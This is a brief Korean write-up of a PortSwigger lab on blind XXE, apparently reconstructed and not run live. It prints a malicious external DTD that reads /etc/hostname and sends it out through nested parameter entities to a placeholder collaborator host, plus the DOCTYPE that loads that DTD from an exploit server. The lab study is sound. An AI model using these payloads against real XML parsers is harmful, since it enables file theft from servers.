# 악성 외부 DTD로 데이터를 유출하는 Blind XXE

- 원문: [Lab](https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

악성 외부 DTD로 파일 내용을 OOB 유출.

## 풀이

exploit 서버에 DTD를 올린다.

```
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://COLLABORATOR/?x=%file;'>">
%eval; %exfil;
```

본문에서 외부 DTD를 호출.

```
<!DOCTYPE x [ <!ENTITY % xxe SYSTEM "http://EXPLOIT/x.dtd"> %xxe; ]>
```

## 포인트

- 중첩 파라미터 엔티티로 파일 내용을 URL에 실어 보낸다.
